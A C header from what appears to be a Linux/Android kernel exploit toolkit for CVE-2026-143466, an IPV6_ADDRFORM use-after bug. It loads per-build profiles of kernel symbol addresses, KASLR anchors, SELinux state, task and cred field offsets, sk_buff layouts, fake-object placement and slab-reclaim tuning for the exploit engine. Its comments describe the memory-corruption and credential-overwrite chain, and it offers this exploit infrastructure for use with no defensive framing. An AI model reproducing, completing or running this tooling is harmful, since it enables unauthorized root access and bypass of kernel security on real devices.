/*
 * CVE-2026-143466 (IPV6_ADDRFORM UAR) - per-build parameters.
 *
 * The upstream porting template hard-codes every kernel value as a KP_ macro
 * in kernel_params.h, which makes one binary per kernel build.  Here the same
 * values come from the profile the app already selects by uname -r, exactly
 * like the timer and DirtyWrap loaders: one binary, one conf per build.
 *
 * The engine source is the template's, unmodified apart from its #include and
 * the rename of main().  It reads KP_* and this header turns each one into a
 * field of the loaded profile, so a value the conf does not set is 0 and the
 * engine refuses to start (kernel_params_complete()).
 *
 * A conf for this exploit names the keys under their KP name without the
 * prefix, lowercased: KP_OFF_SKB_SK -> off_skb_sk, KP_SOCK_RFREE_JT ->
 * sock_rfree_jt.  Anything left out stays zero: a profile is either complete
 * or it is refused, never half-applied.
 */
#ifndef UAR466_PARAMS_H
#define UAR466_PARAMS_H

struct uar466_kp {
    /* profile identity: the same keys every other endgame's profile carries */
    char exploit[64];
    char ksu_kmi[32];
    unsigned long page_size;
    unsigned long schema_version;

    /* build identity, documentation only */
    char kernel_release[128];
    char kernel_build[192];

    /* CFI destructor slots and the symbols the chain dereferences */
    unsigned long sock_rfree_jt;
    unsigned long sock_wfree_jt;
    unsigned long selinux_state;
    unsigned long init_task;
    unsigned long prepare_creds;
    unsigned long tcp_memory_per_cpu_fw_alloc;
    unsigned long ctl_entry;
    unsigned long ctl_data;

    /* oops-printk slide anchors (non-safe read path) */
    unsigned long anchor_m_next_cjt;
    unsigned long anchor_cs_start_cjt;
    unsigned long anchor_bit_wait_e80;
    unsigned long anchor_show_map_cjt;
    unsigned long anchor_show_smap_cjt;
    unsigned long anchor_selinux_sk_free_cjt;
    unsigned long anchor_mount_lock;
    unsigned long anchor_rename_lock4;

    /* address-space geometry */
    unsigned long kaslr_align;
    unsigned long kaslr_max_slide;
    unsigned long direct_map_base;
    unsigned long page_offset;
    unsigned long base_mask;
    unsigned long skb_bad_head;

    /* trace event ids and the PFN oracle / reclaim geometry */
    unsigned int event_inet_sock_set_state;
    unsigned int event_kmem_cache_alloc;
    unsigned int event_mm_page_alloc;
    unsigned long memstart_align;
    unsigned int uds_order;
    unsigned int uds_gfp;
    unsigned long uds_header_len;
    unsigned long tcpv6_req_bytes;
    unsigned long cred_req_bytes;
    unsigned long prepare_creds_callsite_off;

    /* task_struct / cred field offsets */
    unsigned int off_task_tasks;
    unsigned int off_task_tasks_prev;
    unsigned int off_task_cred;
    unsigned int off_cred_uid;
    unsigned int off_cred_gid;
    unsigned int off_cred_euid;
    unsigned int off_cred_egid;
    unsigned int off_cred_fsuid;
    unsigned int off_cred_fsgid;
    unsigned int off_cred_cap_prm;
    unsigned int off_cred_cap_eff;
    unsigned int off_cred_cap_bset;
    unsigned int off_cred_cap_inh;
    unsigned int off_cred_securebits;
    unsigned int off_ctl_data;
    unsigned int off_ctl_data_hi;

    /* socket / proto / sk_buff offsets */
    unsigned int off_sock_rmem_alloc;
    unsigned int off_sock_sk_prot;
    unsigned int off_sock_sk_forward_alloc;
    unsigned int off_sock_sk_wmem_alloc;
    unsigned int off_proto_memory_allocated;
    unsigned int off_proto_per_cpu_fw_alloc;
    unsigned int off_skb_sk;
    unsigned int off_skb_destructor;
    unsigned int off_skb_truesize;
    unsigned int off_skb_users;
    unsigned int off_skb_head;
    unsigned int off_skb_end;
    unsigned int off_skb_cloned;
    unsigned int off_skb_active_extensions;
    unsigned int off_skb_fclone_ref;
    unsigned int off_skb_shinfo_dataref;

    /* ipv6_pinfo offsets the stale pointer is written through */
    unsigned int off_ipv6_pinfo_acl;
    unsigned int off_ipv6_pinfo_opt;
    unsigned int off_ipv6_pinfo_pktoptions;
    unsigned int off_ipv6_pinfo_rxpmtu;

    /* TCPv6 slab geometry and the fake-object page layout */
    unsigned long tcpv6_object_bytes;
    unsigned int tcpv6_objects_per_slab;
    unsigned int off_tcp6_pinfo;
    unsigned long off_fake_skb;
    unsigned long off_fake_shinfo;
    unsigned long off_fake_sock;
    unsigned long off_fake_proto;
    unsigned long off_fake_dummy;

    /* Releasing a freed tcp6_sock slab back to buddy.  SLUB keeps freed
     * slabs on its per-node partial list and only hands them back once the
     * list is over min_partial, so the reclaim page cannot appear until the
     * cache is churned.  churn_rounds is how many batches of churn_sockets
     * TCPv6 sockets are opened and closed after the parents go, and
     * release_delay_ms is the settle time for the RCU/workqueue free first. */
    unsigned int churn_rounds;
    unsigned int churn_sockets;
    unsigned int release_delay_ms;
};

extern struct uar466_kp uar466_kp;

/* --- the engine's KP_* names, now profile fields ------------------------- */

#define KP_KERNEL_RELEASE (uar466_kp.kernel_release)
#define KP_KERNEL_BUILD (uar466_kp.kernel_build)

#define KP_SOCK_RFREE_JT (uar466_kp.sock_rfree_jt)
#define KP_SOCK_WFREE_JT (uar466_kp.sock_wfree_jt)
#define KP_SELINUX_STATE (uar466_kp.selinux_state)
#define KP_INIT_TASK (uar466_kp.init_task)
#define KP_PREPARE_CREDS (uar466_kp.prepare_creds)
#define KP_TCP_MEMORY_PER_CPU_FW_ALLOC (uar466_kp.tcp_memory_per_cpu_fw_alloc)
#define KP_CTL_ENTRY (uar466_kp.ctl_entry)
#define KP_CTL_DATA (uar466_kp.ctl_data)

#define KP_ANCHOR_M_NEXT_CJT (uar466_kp.anchor_m_next_cjt)
#define KP_ANCHOR_CS_START_CJT (uar466_kp.anchor_cs_start_cjt)
#define KP_ANCHOR_BIT_WAIT_E80 (uar466_kp.anchor_bit_wait_e80)
#define KP_ANCHOR_SHOW_MAP_CJT (uar466_kp.anchor_show_map_cjt)
#define KP_ANCHOR_SHOW_SMAP_CJT (uar466_kp.anchor_show_smap_cjt)
#define KP_ANCHOR_SELINUX_SK_FREE_CJT (uar466_kp.anchor_selinux_sk_free_cjt)
#define KP_ANCHOR_MOUNT_LOCK (uar466_kp.anchor_mount_lock)
#define KP_ANCHOR_RENAME_LOCK4 (uar466_kp.anchor_rename_lock4)

#define KP_KASLR_ALIGN (uar466_kp.kaslr_align)
#define KP_KASLR_MAX_SLIDE (uar466_kp.kaslr_max_slide)
#define KP_DIRECT_MAP_BASE (uar466_kp.direct_map_base)
#define KP_PAGE_OFFSET (uar466_kp.page_offset)
#define KP_BASE_MASK (uar466_kp.base_mask)
#define KP_SKB_BAD_HEAD (uar466_kp.skb_bad_head)

#define KP_EVENT_INET_SOCK_SET_STATE (uar466_kp.event_inet_sock_set_state)
#define KP_EVENT_KMEM_CACHE_ALLOC (uar466_kp.event_kmem_cache_alloc)
#define KP_EVENT_MM_PAGE_ALLOC (uar466_kp.event_mm_page_alloc)
#define KP_MEMSTART_ALIGN (uar466_kp.memstart_align)
#define KP_UDS_ORDER (uar466_kp.uds_order)
#define KP_UDS_GFP (uar466_kp.uds_gfp)
#define KP_UDS_HEADER_LEN (uar466_kp.uds_header_len)
#define KP_TCPV6_REQ_BYTES (uar466_kp.tcpv6_req_bytes)
/* bytes_req of the prepare_creds kmem_cache_alloc record: sizeof(struct cred)
 * with the credential's allocation flags.  The engine's template hard-codes
 * 168; this build's cred_jar object_size is 176. */
#define KP_CRED_REQ_BYTES (uar466_kp.cred_req_bytes)
#define KP_PREPARE_CREDS_CALLSITE_OFF (uar466_kp.prepare_creds_callsite_off)

#define KP_OFF_TASK_TASKS (uar466_kp.off_task_tasks)
#define KP_OFF_TASK_TASKS_PREV (uar466_kp.off_task_tasks_prev)
#define KP_OFF_TASK_CRED (uar466_kp.off_task_cred)
#define KP_OFF_CRED_UID (uar466_kp.off_cred_uid)
#define KP_OFF_CRED_GID (uar466_kp.off_cred_gid)
#define KP_OFF_CRED_EUID (uar466_kp.off_cred_euid)
#define KP_OFF_CRED_EGID (uar466_kp.off_cred_egid)
#define KP_OFF_CRED_FSUID (uar466_kp.off_cred_fsuid)
#define KP_OFF_CRED_FSGID (uar466_kp.off_cred_fsgid)
#define KP_OFF_CRED_CAP_PRM (uar466_kp.off_cred_cap_prm)
#define KP_OFF_CRED_CAP_EFF (uar466_kp.off_cred_cap_eff)
#define KP_OFF_CRED_CAP_BSET (uar466_kp.off_cred_cap_bset)
#define KP_OFF_CRED_CAP_INH (uar466_kp.off_cred_cap_inh)
#define KP_OFF_CRED_SECUREBITS (uar466_kp.off_cred_securebits)
#define KP_OFF_CTL_DATA (uar466_kp.off_ctl_data)
#define KP_OFF_CTL_DATA_HI (uar466_kp.off_ctl_data_hi)

#define KP_OFF_SOCK_RMEM_ALLOC (uar466_kp.off_sock_rmem_alloc)
#define KP_OFF_SOCK_SK_PROT (uar466_kp.off_sock_sk_prot)
#define KP_OFF_SOCK_SK_FORWARD_ALLOC (uar466_kp.off_sock_sk_forward_alloc)
#define KP_OFF_SOCK_SK_WMEM_ALLOC (uar466_kp.off_sock_sk_wmem_alloc)
#define KP_OFF_PROTO_MEMORY_ALLOCATED (uar466_kp.off_proto_memory_allocated)
#define KP_OFF_PROTO_PER_CPU_FW_ALLOC (uar466_kp.off_proto_per_cpu_fw_alloc)
#define KP_OFF_SKB_SK (uar466_kp.off_skb_sk)
#define KP_OFF_SKB_DESTRUCTOR (uar466_kp.off_skb_destructor)
#define KP_OFF_SKB_TRUESIZE (uar466_kp.off_skb_truesize)
#define KP_OFF_SKB_USERS (uar466_kp.off_skb_users)
#define KP_OFF_SKB_HEAD (uar466_kp.off_skb_head)
#define KP_OFF_SKB_END (uar466_kp.off_skb_end)
#define KP_OFF_SKB_CLONED (uar466_kp.off_skb_cloned)
#define KP_OFF_SKB_ACTIVE_EXTENSIONS (uar466_kp.off_skb_active_extensions)
#define KP_OFF_SKB_FCLONE_REF (uar466_kp.off_skb_fclone_ref)
#define KP_OFF_SKB_SHINFO_DATAREF (uar466_kp.off_skb_shinfo_dataref)

#define KP_OFF_IPV6_PINFO_ACL (uar466_kp.off_ipv6_pinfo_acl)
#define KP_OFF_IPV6_PINFO_OPT (uar466_kp.off_ipv6_pinfo_opt)
#define KP_OFF_IPV6_PINFO_PKTOPTIONS (uar466_kp.off_ipv6_pinfo_pktoptions)
#define KP_OFF_IPV6_PINFO_RXPMTU (uar466_kp.off_ipv6_pinfo_rxpmtu)

#define KP_TCPV6_OBJECT_BYTES (uar466_kp.tcpv6_object_bytes)
#define KP_TCPV6_OBJECTS_PER_SLAB (uar466_kp.tcpv6_objects_per_slab)
#define KP_OFF_TCP6_PINFO (uar466_kp.off_tcp6_pinfo)
#define KP_OFF_FAKE_SKB (uar466_kp.off_fake_skb)
#define KP_OFF_FAKE_SHINFO (uar466_kp.off_fake_shinfo)
#define KP_OFF_FAKE_SOCK (uar466_kp.off_fake_sock)
#define KP_OFF_FAKE_PROTO (uar466_kp.off_fake_proto)
#define KP_OFF_FAKE_DUMMY (uar466_kp.off_fake_dummy)

/* Slab release tuning (see struct uar466_kp). */
#define KP_CHURN_ROUNDS (uar466_kp.churn_rounds)
#define KP_CHURN_SOCKETS (uar466_kp.churn_sockets)
#define KP_RELEASE_DELAY_MS (uar466_kp.release_delay_ms)

/* True when every value the engine dereferences is non-zero.  The engine
 * calls this before it opens a socket. */
int kernel_params_complete(void);

/*
 * Load a profile into uar466_kp.  Returns 0 on success and leaves the struct
 * zeroed on any failure, so a bad conf can never leave a partial profile
 * behind.  `why` receives a one-line reason when it returns non-zero.
 */
int uar466_params_load(const char *path, char *why, unsigned long why_len);

/* The profile's release string, for the loader's own gates. */
const char *uar466_params_release(void);

#endif
